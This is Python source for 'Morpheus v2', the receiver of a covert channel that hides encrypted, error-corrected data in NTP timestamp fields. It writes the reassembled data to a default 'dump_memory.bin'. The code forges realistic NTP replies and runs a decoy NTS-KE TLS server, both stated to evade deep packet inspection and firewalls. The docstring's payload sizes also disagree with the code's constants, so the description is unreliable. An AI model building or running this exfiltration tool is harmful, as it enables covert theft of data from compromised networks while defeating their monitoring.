#!/usr/bin/env python3
"""Morpheus v2 — NTP covert channel receiver (Python).

Aligned with morpheus.c v2 protocol:
  - ChaCha20 per-packet encryption (nonce = seq number)
  - 32-byte payload in 4 NTP timestamp fields (offsets 16-47)
  - Payload layout: [4B seq plaintext][28B encrypted fragment data]
  - FEC: Reed-Solomon over GF(256), byte-complete, k=16 m=5
  - Header marker: seq = 0xFFFFFFFF
  - Feedback on configurable port
"""

import socket
import struct
import sys
import zlib
import logging
import time
import argparse
import os
import ssl
import threading
import subprocess
import tempfile

# --- Configuration ---
BLOCK_K = 16
BLOCK_M = 5
FRAGMENT_DATA_SIZE = 12
PAYLOAD_SIZE = 16
FEEDBACK_PORT = 124
BASE_TIMEOUT = 60 * 60 * 24 * 5  # 5 days

logging.basicConfig(level=logging.INFO, format='%(asctime)s [%(levelname)s] %(message)s')

# --- ChaCha20 (RFC 8439) ---

def _rotl32(v, n):
    return ((v << n) | (v >> (32 - n))) & 0xFFFFFFFF

def _quarter_round(s, a, b, c, d):
    s[a] = (s[a] + s[b]) & 0xFFFFFFFF; s[d] ^= s[a]; s[d] = _rotl32(s[d], 16)
    s[c] = (s[c] + s[d]) & 0xFFFFFFFF; s[b] ^= s[c]; s[b] = _rotl32(s[b], 12)
    s[a] = (s[a] + s[b]) & 0xFFFFFFFF; s[d] ^= s[a]; s[d] = _rotl32(s[d], 8)
    s[c] = (s[c] + s[d]) & 0xFFFFFFFF; s[b] ^= s[c]; s[b] = _rotl32(s[b], 7)

def _chacha20_block(state):
    s = list(state)
    for _ in range(10):
        _quarter_round(s, 0,4,8,12); _quarter_round(s, 1,5,9,13)
        _quarter_round(s, 2,6,10,14); _quarter_round(s, 3,7,11,15)
        _quarter_round(s, 0,5,10,15); _quarter_round(s, 1,6,11,12)
        _quarter_round(s, 2,7,8,13); _quarter_round(s, 3,4,9,14)
    return [(s[i] + state[i]) & 0xFFFFFFFF for i in range(16)]

def chacha20_decrypt(key: bytes, nonce: bytes, data: bytes) -> bytes:
    assert len(key) == 32 and len(nonce) == 12
    state = [
        0x61707865, 0x3320646e, 0x79622d32, 0x6b206574,
        *struct.unpack('<8I', key),
        0,  # counter
        *struct.unpack('<3I', nonce),
    ]
    out = bytearray()
    off = 0
    while off < len(data):
        ks_words = _chacha20_block(state)
        state[12] = (state[12] + 1) & 0xFFFFFFFF
        ks = b''.join(w.to_bytes(4, 'little') for w in ks_words)
        chunk = min(64, len(data) - off)
        for i in range(chunk):
            out.append(data[off + i] ^ ks[i])
        off += chunk
    return bytes(out)

def seq_to_nonce(seq: int) -> bytes:
    return b'\x00' * 8 + struct.pack('>I', seq)

def derive_seq_mask(key: bytes) -> int:
    nonce = b'\xff' * 12
    buf = chacha20_decrypt(key, nonce, b'\x00' * 4)
    return struct.unpack('>I', buf)[0]

# --- GF(256) ---
GF_EXP = [0] * 512
GF_LOG = [0] * 256

def init_gf():
    x = 1
    for i in range(255):
        GF_EXP[i] = x
        GF_LOG[x] = i
        x = ((x << 1) ^ (0x1d if x & 0x80 else 0)) & 0xFF
    for i in range(255, 512):
        GF_EXP[i] = GF_EXP[i - 255]

init_gf()

def gf_mul(a, b):
    if a == 0 or b == 0:
        return 0
    return GF_EXP[(GF_LOG[a] + GF_LOG[b]) % 255]

def gf_inv(a):
    if a == 0:
        raise ZeroDivisionError
    return GF_EXP[255 - GF_LOG[a]]

# --- RS decoder (Gauss over GF(256)) ---

def rs_solve(equations, k):
    """Solve k×k system over GF(256). equations = list of (row[k], y)."""
    n = len(equations)
    A = [list(row) + [y] for row, y in equations]
    for col in range(k):
        pivot = next((r for r in range(col, n) if A[r][col] != 0), None)
        if pivot is None:
            raise ValueError("Singular RS system")
        A[col], A[pivot] = A[pivot], A[col]
        inv_p = gf_inv(A[col][col])
        for j in range(col, k + 1):
            A[col][j] = gf_mul(A[col][j], inv_p)
        for r in range(n):
            if r != col and A[r][col] != 0:
                f = A[r][col]
                for j in range(col, k + 1):
                    A[r][j] ^= gf_mul(f, A[col][j])
    return [A[i][k] for i in range(k)]

def rs_decode_block(block_data, fec_data, k_block):
    """Recover missing fragments in a block using RS.

    block_data: dict {local_idx: bytes(FRAGMENT_DATA_SIZE)}
    fec_data:   dict {parity_idx: bytes(FRAGMENT_DATA_SIZE)}
    Returns:    dict {local_idx: bytes(FRAGMENT_DATA_SIZE)} for recovered fragments.
    """
    recovered = {}
    missing = [i for i in range(k_block) if i not in block_data]
    if not missing:
        return recovered

    # solve per byte position
    result_bytes = {i: bytearray(FRAGMENT_DATA_SIZE) for i in missing}

    for b in range(FRAGMENT_DATA_SIZE):
        equations = []
        # known data fragments → identity rows
        for i in range(k_block):
            if i in block_data:
                row = [0] * k_block
                row[i] = 1
                equations.append((row, block_data[i][b]))
        # FEC parity → Vandermonde rows
        for j, frag in fec_data.items():
            row = [GF_EXP[(i * (j + 1)) % 255] for i in range(k_block)]
            equations.append((row, frag[b]))

        if len(equations) < k_block:
            raise ValueError(f"Not enough equations for byte pos {b}")

        sol = rs_solve(equations[:k_block], k_block)
        for i in missing:
            result_bytes[i][b] = sol[i]

    for i in missing:
        recovered[i] = bytes(result_bytes[i])
    return recovered

# --- NTP Response (DPI evasion, NTPv4 compliant) ---
NTP_EPOCH_OFFSET = 2208988800
import hashlib, random

# persistent state for realistic root delay/dispersion drift
_root_delay = 0x0010
_root_dispersion = 0x0020

def build_ntp_response(request_pkt: bytes, server_ip: str = '127.0.0.1') -> bytes:
    global _root_delay, _root_dispersion
    resp = bytearray(48)
    client_vn = (request_pkt[0] >> 3) & 0x07 if len(request_pkt) > 0 else 4
    if client_vn < 3: client_vn = 4
    # LI=0, echo client VN, Mode=4 (server)
    resp[0] = (0 << 6) | (client_vn << 3) | 4
    resp[1] = 2  # stratum 2
    resp[2] = request_pkt[2] if len(request_pkt) > 2 else 6
    resp[3] = 0xEC & 0xFF  # precision -20

    # root delay: drift ±1 (realistic jitter)
    _root_delay += random.randint(-1, 1)
    _root_delay = max(0x0008, min(0x0040, _root_delay))
    struct.pack_into('>I', resp, 4, _root_delay)

    # root dispersion: slowly increases
    _root_dispersion += random.randint(0, 1)
    if _root_dispersion > 0x0100:
        _root_dispersion = 0x0020
    struct.pack_into('>I', resp, 8, _root_dispersion)

    # reference ID: hash of server IP (stratum 2 convention)
    ref_id = hashlib.md5(server_ip.encode()).digest()[:4]
    resp[12:16] = ref_id

    now = int(time.time()) + NTP_EPOCH_OFFSET
    struct.pack_into('>I', resp, 16, now - 3)
    struct.pack_into('>I', resp, 20, random.randint(0, 0xFFFFFFFF))
    # originate = echo client transmit
    resp[24:28] = request_pkt[40:44]
    resp[28:32] = request_pkt[44:48]
    struct.pack_into('>I', resp, 32, now)
    struct.pack_into('>I', resp, 36, random.randint(0, 0xFFFFFFFF))
    struct.pack_into('>I', resp, 40, now)
    struct.pack_into('>I', resp, 44, random.randint(0, 0xFFFFFFFF))
    return bytes(resp)

def is_kod_packet(pkt: bytes) -> bool:
    """Check if incoming is a KoD (Kiss-of-Death) from another NTP source."""
    if len(pkt) < 48: return False
    stratum = pkt[1]
    return stratum == 0 and pkt[12:16] in (b'DENY', b'RSTR', b'RATE')

# --- Receiver ---

def run_receiver(host, port, output_file, key_hex, base_timeout=BASE_TIMEOUT):
    key = bytes.fromhex(key_hex)
    if len(key) != 32:
        logging.error("Key must be 64 hex chars (256 bits).")
        sys.exit(1)

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 1 << 20)
    try:
        sock.bind((host, port))
    except Exception as e:
        logging.error(f"Bind {port}: {e}")
        sys.exit(1)
    sock.settimeout(5)
    logging.info(f"Listening on {host}:{port}")

    seq_mask = derive_seq_mask(key)
    logging.info(f"Seq mask derived from key.")

    header_received = False
    total_fragments = total_size = 0
    data_packets = {}   # seq -> bytes(FRAGMENT_DATA_SIZE)
    fec_packets = {}    # (block_idx, parity_idx) -> bytes(FRAGMENT_DATA_SIZE)
    start = time.time()
    sender_addr = None

    while True:
        try:
            pkt, addr = sock.recvfrom(2048)
        except socket.timeout:
            if time.time() - start > base_timeout:
                logging.warning("Timeout.")
                break
            continue

        if sender_addr is None:
            sender_addr = addr

        if len(pkt) < 48:
            continue

        # KoD from real NTP infra — ignore (we're not a real server)
        if is_kod_packet(pkt):
            continue

        # send NTP server response with realistic RTT jitter
        try:
            time.sleep(random.uniform(0.001, 0.035))  # 1-35ms simulated network delay
            resp = build_ntp_response(pkt, host or '127.0.0.1')
            sock.sendto(resp, addr)
        except OSError:
            pass

        # extract 16-byte payload from the 4 fraction fields
        payload = bytearray(pkt[20:24] + pkt[28:32] + pkt[36:40] + pkt[44:48])
        seq_masked = struct.unpack('>I', payload[0:4])[0]
        seq_raw = seq_masked ^ seq_mask

        # --- header ---
        if seq_raw == 0xFFFFFFFF:
            if not header_received:
                nonce = seq_to_nonce(0xFFFFFFFF)
                decrypted_hdr = chacha20_decrypt(key, nonce, bytes(payload[4:16]))
                total_fragments = struct.unpack('>I', decrypted_hdr[0:4])[0]
                total_size = struct.unpack('>I', decrypted_hdr[4:8])[0]
                header_received = True
                logging.info(f"Header: {total_fragments} fragments, {total_size} bytes compressed.")
            continue

        if not header_received:
            continue

        encrypted = bytes(payload[4:16])

        # --- FEC packet (high bit set) ---
        if seq_raw & 0x80000000:
            fec_idx = seq_raw & 0x7FFFFFFF
            block_idx = fec_idx // BLOCK_M
            parity_idx = fec_idx % BLOCK_M
            nonce = seq_to_nonce(seq_raw)
            decrypted = chacha20_decrypt(key, nonce, encrypted)
            fec_packets[(block_idx, parity_idx)] = decrypted
            continue

        # --- data packet ---
        seq = seq_raw
        if seq >= total_fragments:
            continue  # out of range or decoy — skip silently

        nonce = seq_to_nonce(seq)
        decrypted = chacha20_decrypt(key, nonce, encrypted)
        data_packets[seq] = decrypted

        if len(data_packets) % 1000 == 0 or len(data_packets) == total_fragments:
            pct = len(data_packets) / total_fragments * 100
            logging.info(f"Progress: {len(data_packets)}/{total_fragments} ({pct:.1f}%)")

        if len(data_packets) == total_fragments:
            logging.info("All data received.")
            break

    sock.close()
    logging.info(f"Received {len(data_packets)}/{total_fragments} data, {len(fec_packets)} FEC.")

    # --- RS recovery per block ---
    num_blocks = (total_fragments + BLOCK_K - 1) // BLOCK_K
    for b in range(num_blocks):
        bstart = b * BLOCK_K
        k_block = min(BLOCK_K, total_fragments - bstart)
        bd = {}
        for i in range(k_block):
            s = bstart + i
            if s in data_packets:
                bd[i] = data_packets[s]
        if len(bd) == k_block:
            continue
        fd = {}
        for j in range(BLOCK_M):
            if (b, j) in fec_packets:
                fd[j] = fec_packets[(b, j)]
        try:
            rec = rs_decode_block(bd, fd, k_block)
            for i, frag in rec.items():
                data_packets[bstart + i] = frag
                logging.info(f"Recovered fragment {bstart + i} via RS.")
        except Exception as e:
            logging.error(f"RS block {b} failed: {e}")

    # --- reassemble ---
    buf = bytearray(total_fragments * FRAGMENT_DATA_SIZE)
    for seq in range(total_fragments):
        frag = data_packets.get(seq, b'\x00' * FRAGMENT_DATA_SIZE)
        off = seq * FRAGMENT_DATA_SIZE
        buf[off:off + FRAGMENT_DATA_SIZE] = frag[:FRAGMENT_DATA_SIZE]
    buf = buf[:total_size]

    # --- decompress ---
    try:
        dump = zlib.decompress(bytes(buf))
        with open(output_file, 'wb') as f:
            f.write(dump)
        logging.info(f"Dump written: {output_file} ({len(dump)} bytes)")
    except Exception as e:
        logging.error(f"Decompression failed: {e}")
        fallback = output_file + '.compressed'
        with open(fallback, 'wb') as f:
            f.write(bytes(buf))
        logging.info(f"Raw compressed saved: {fallback}")

    # --- feedback ---
    missing = [i for i in range(total_fragments) if i not in data_packets]
    if missing and sender_addr:
        logging.info(f"{len(missing)} fragments still missing, sending feedback.")
        fb = struct.pack('>I', len(missing))
        for seq in missing:
            fb += struct.pack('>I', seq)
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.sendto(fb, (sender_addr[0], FEEDBACK_PORT))
            logging.info(f"Feedback sent to {sender_addr[0]}:{FEEDBACK_PORT}")
    elif not missing:
        # send zero-missing feedback so client knows to stop
        fb = struct.pack('>I', 0)
        if sender_addr:
            with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
                s.sendto(fb, (sender_addr[0], FEEDBACK_PORT))

# =======================
#   NTS-KE SERVER (RFC 8915 §4)
# =======================
# TLS server on port 4460 — provides real NTS cookies to client
# so NGFW sees a legitimate NTS-KE handshake before NTP traffic

NTS_KE_PORT = 4460
NTS_NUM_COOKIES = 8

def generate_self_signed_cert(certfile, keyfile):
    """Generate a self-signed cert via openssl CLI."""
    subprocess.run([
        'openssl', 'req', '-x509', '-newkey', 'rsa:2048',
        '-keyout', keyfile, '-out', certfile,
        '-days', '365', '-nodes', '-subj', '/CN=ntp.pool.local',
    ], capture_output=True, check=True)

def handle_nts_ke_client(conn, addr):
    """Handle one NTS-KE client: read request, send cookies."""
    try:
        data = conn.recv(4096)
        if len(data) < 4:
            return

        resp = bytearray()
        # Next Protocol Negotiation: NTPv4 (critical)
        resp += struct.pack('>HH', 0x8001, 2) + b'\x00\x00'
        # AEAD Algorithm: AEAD_AES_SIV_CMAC_256 = 15
        resp += struct.pack('>HH', 0x0004, 2) + b'\x00\x0f'
        # 8 cookies (opaque, 108 bytes each — realistic size)
        for _ in range(NTS_NUM_COOKIES):
            cookie = os.urandom(108)
            resp += struct.pack('>HH', 0x0005, len(cookie)) + cookie
        # End of Message (critical)
        resp += struct.pack('>HH', 0x8000, 0)

        conn.sendall(resp)
        logging.info(f"NTS-KE: sent {NTS_NUM_COOKIES} cookies to {addr[0]}")
    except Exception as e:
        logging.debug(f"NTS-KE client error: {e}")
    finally:
        conn.close()

def run_nts_ke_server(host, certfile=None, keyfile=None):
    """Run NTS-KE TLS server on port 4460 (background thread)."""
    tmpdir = tempfile.mkdtemp(prefix='morpheus_nts_')
    if not certfile:
        certfile = os.path.join(tmpdir, 'nts.pem')
        keyfile = os.path.join(tmpdir, 'nts.key')
        try:
            generate_self_signed_cert(certfile, keyfile)
            logging.info(f"NTS-KE: generated self-signed cert")
        except Exception as e:
            logging.warning(f"NTS-KE: cert generation failed ({e}), NTS-KE disabled")
            return

    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain(certfile, keyfile)

    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        srv.bind((host, NTS_KE_PORT))
    except Exception as e:
        logging.warning(f"NTS-KE: bind {NTS_KE_PORT} failed ({e}), NTS-KE disabled")
        return
    srv.listen(5)
    logging.info(f"NTS-KE: TLS server on {host}:{NTS_KE_PORT}")

    while True:
        try:
            raw_conn, addr = srv.accept()
            conn = ctx.wrap_socket(raw_conn, server_side=True)
            threading.Thread(target=handle_nts_ke_client, args=(conn, addr), daemon=True).start()
        except ssl.SSLError:
            pass
        except Exception as e:
            logging.debug(f"NTS-KE accept error: {e}")


if __name__ == '__main__':
    p = argparse.ArgumentParser(description='Morpheus v2 NTP receiver')
    p.add_argument('--host', default='0.0.0.0')
    p.add_argument('--port', type=int, default=123)
    p.add_argument('--output', default='dump_memory.bin')
    p.add_argument('--key', required=True, help='64-char hex key (same as client)')
    p.add_argument('--timeout', type=int, default=BASE_TIMEOUT)
    p.add_argument('--no-nts', action='store_true', help='disable NTS-KE server')
    p.add_argument('--nts-cert', help='TLS cert for NTS-KE (auto-generated if omitted)')
    p.add_argument('--nts-key', help='TLS key for NTS-KE')
    args = p.parse_args()

    if not args.no_nts:
        t = threading.Thread(target=run_nts_ke_server,
                           args=(args.host, args.nts_cert, args.nts_key), daemon=True)
        t.start()

    run_receiver(args.host, args.port, args.output, args.key, args.timeout)
